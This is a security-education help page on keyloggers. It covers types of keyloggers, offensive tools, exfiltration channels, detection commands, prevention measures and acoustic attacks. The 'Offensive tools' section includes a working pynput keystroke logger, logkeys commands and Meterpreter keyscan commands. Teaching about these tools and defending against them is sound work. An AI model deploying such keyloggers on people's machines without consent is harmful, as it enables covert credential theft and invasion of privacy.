---
title: Keylogging
description: Hardware and software keyloggers — types, offensive tools, detection, prevention and legal framework.
---

## What is a keylogger? {#intro}

A **keylogger** records a user's keystrokes without their knowledge. It can be **software** (a program installed on the system) or **hardware** (a physical device connected between the keyboard and the computer).

```
┌───────────┐           ┌───────────────┐           ┌───────────┐
│ Keyboard  │  ──────>  │   Keylogger   │  ──────>  │  System   │
└───────────┘  keys     │  (intercept)  │  keys     └───────────┘
                        └───────────────┘
                                │
                                ▼
                        ┌───────────────┐
                        │     Logs      │
                        │    sent to    │
                        │  the attacker │
                        └───────────────┘
```

> **Legal reminder**: Using keyloggers without authorization is a criminal offense (article 323-1 of the Penal Code). These techniques must only be used in an authorized context: pentest, CTF, personal lab.

## Types of keyloggers {#types}

### Software keyloggers

| Type                  | Level           | Description                                        | Detection      |
| --------------------- | --------------- | -------------------------------------------------- | -------------- |
| **Kernel-level**      | Kernel (ring 0) | Intercepts keystrokes at the keyboard driver level | Very difficult |
| **API-level**         | Userspace       | Uses system APIs (SetWindowsHookEx, Xlib)          | Medium         |
| **Form grabber**      | Application     | Captures data submitted in web forms               | Medium         |
| **Memory injection**  | Process         | Injects itself into a legitimate process (browser) | Difficult      |
| **Browser extension** | Browser         | Malicious extension that captures input            | Easy           |
| **Screen recorder**   | Screen          | Captures the screen in addition to keystrokes      | Medium         |

### Hardware keyloggers

| Type                | Description                                             | Detection            |
| ------------------- | ------------------------------------------------------- | -------------------- |
| **USB inline**      | Device between the USB keyboard and the computer's port | Visual inspection    |
| **PS/2 inline**     | Same principle, PS/2 connector                          | Visual inspection    |
| **Modified cable**  | Keyboard cable with a built-in recording chip           | Very difficult       |
| **Wi-Fi keylogger** | Device that transmits keystrokes over Wi-Fi             | Network analysis     |
| **Firmware**        | Modifies the keyboard's firmware                        | Very difficult       |
| **Acoustic**        | Analyzes the sound of keystrokes to guess the keys      | Impossible to spot   |
| **Electromagnetic** | Captures EM emissions from the keyboard cable (TEMPEST) | Specialized hardware |

```
USB inline keylogger (physical appearance):

┌───────────┐         ┌─────────────────────┐         ┌───────────────┐
│ Keyboard  │  ────>  │  ■■■ Keylogger ■■■  │  ────>  │  PC USB port  │
│   (USB)   │         │   (looks like an    │         └───────────────┘
└───────────┘         │      adapter)       │
                      └─────────────────────┘
                         Stores keystrokes
                         on internal memory
```

## Offensive tools {#tools}

### logkeys (Linux)

**logkeys** is an open source keylogger for Linux that works at the input device level.

```bash
# Install logkeys
sudo apt install logkeys

# Start logging (writes to /var/log/logkeys.log)
sudo logkeys --start

# Start with custom output file
sudo logkeys --start --output /tmp/keylog.txt

# Stop logging
sudo logkeys --stop
```

### pynput (Python)

A cross-platform Python library for capturing keyboard and mouse events.

```python
# pip install pynput
from pynput.keyboard import Listener

def on_press(key):
    with open("/tmp/keylog.txt", "a") as f:
        f.write(str(key) + "\n")

with Listener(on_press=on_press) as listener:
    listener.join()
```

> This kind of script is frequently used in CTF challenges and to demonstrate how easy it is to write a basic keylogger.

### Meterpreter (Metasploit)

After gaining access via Metasploit, the keyscan module is built in.

```bash
# Start keylogger on compromised target
meterpreter > keyscan_start
# Starting the keystroke sniffer...

# Dump captured keystrokes
meterpreter > keyscan_dump
# Dumping captured keystrokes...
# admin Password123!

# Stop keylogger
meterpreter > keyscan_stop
```

### Other tools

| Tool                                 | Platform | Description                            |
| ------------------------------------ | -------- | -------------------------------------- |
| **logkeys**                          | Linux    | Lightweight, open source keylogger     |
| **pynput**                           | Multi    | Python library, easy to script         |
| **Meterpreter**                      | Multi    | Module built into Metasploit           |
| **SET (Social-Engineering Toolkit)** | Linux    | Can deploy a keylogger via phishing    |
| **PowerShell Empire**                | Windows  | Keylogger module for post-exploitation |

## Data exfiltration {#exfiltration}

Once the keystrokes are captured, the attacker must retrieve them:

| Method             | Description                                      | Detection              |
| ------------------ | ------------------------------------------------ | ---------------------- |
| **Local file**     | Stored on disk, retrieved manually               | File analysis          |
| **Email**          | Periodic sending of logs by email                | Network analysis       |
| **HTTP/HTTPS**     | Sending to a server controlled by the attacker   | Network analysis (TLS) |
| **DNS tunneling**  | Data encoded in DNS requests                     | DNS analysis           |
| **USB (hardware)** | Physical retrieval of the device                 | Physical inspection    |
| **Wi-Fi**          | Wireless transmission (hardware Wi-Fi keylogger) | RF spectrum analysis   |

## Detection {#detection}

### Detecting software keyloggers

```bash
# Check suspicious processes (Linux)
ps aux | grep -i key
ps aux | grep -i log

# Check for unknown kernel modules
lsmod | grep -v "^Module"

# Monitor system calls related to keyboard input
strace -e read -p $(pidof target_process) 2>&1 | head

# Check open files on input devices
lsof /dev/input/event*

# Check for suspicious network connections (exfiltration)
ss -tunapl | grep ESTABLISHED
netstat -tunapl | grep ESTABLISHED

# Check recently modified files
find /tmp /var/log -name "*.txt" -mmin -60
```

### Detecting hardware keyloggers

- **Visual inspection**: check that no unknown device is connected between the keyboard and the computer
- **Keyboard weight**: a modified keyboard may be heavier
- **USB ports**: check connected USB devices with `lsusb`
- **Check cables**: look for bulges or suspicious housings

```bash
# List all USB devices
lsusb

# Detailed USB device information
lsusb -v 2>/dev/null | grep -A5 "idVendor"

# Monitor USB events in real-time
sudo udevadm monitor --property
```

## Prevention {#prevention}

### Technical measures

| Measure                   | Effectiveness against software | Effectiveness against hardware |
| ------------------------- | ------------------------------ | ------------------------------ |
| **Antivirus / EDR**       | Good                           | None                           |
| **Virtual keyboard**      | Good (API-level)               | Total                          |
| **Keystroke encryption**  | Good                           | Partial                        |
| **MFA / 2FA**             | Limits the impact              | Limits the impact              |
| **Physical inspection**   | None                           | Good                           |
| **Permission management** | Good (prevents install)        | None                           |
| **Network monitoring**    | Detects exfiltration           | Detects Wi-Fi exfiltration     |

### Best practices

- **Keep the system up to date** — Keyloggers often exploit known vulnerabilities
- **Do not install unverified software** — Main source of infection
- **Use a password manager** — Auto-fill avoids typing passwords
- **Enable MFA** — Even if the password is captured, the second factor protects
- **Regularly inspect USB ports** — Especially on publicly accessible machines
- **Monitor processes** — Alert on processes accessing input devices
- **Use an EDR** — Endpoint Detection and Response to detect suspicious behavior

## Acoustic keylogging {#acoustic}

An advanced technique consists of analyzing the **sound** of keystrokes to guess which keys were pressed. Each key produces a slightly different sound.

```
┌───────────┐         ┌──────────────┐         ┌───────────────┐         ┌───────────┐
│ Keyboard  │  ────>  │  Microphone  │  ────>  │  ML analysis  │  ────>  │Recognized │
│  (sound)  │         │  (capture)   │         │   (AI model)  │         │   text    │
└───────────┘         └──────────────┘         └───────────────┘         └───────────┘
```

Researchers have demonstrated accuracy rates of **over 90%** using deep learning models trained on keystroke sounds. This attack can be carried out:

- Via a **nearby microphone**
- Via a **video call** (Zoom, Teams) where the keyboard sound is audible
- Via a **smartphone** placed next to the keyboard

> **Protection**: use a silent (membrane) keyboard, enable background noise, or use a virtual keyboard for sensitive input.

## Going further {#next}

- [Passwords](/en/help/hacking/passwords) — why passwords are vulnerable
- [Bruteforce](/en/help/hacking/bruteforce) — cracking captured passwords
- [Privilege escalation](/en/help/hacking/privesc) — installing a keylogger after compromise
- [Toolkit](/en/help/hacking/tools) — overview of offensive tools
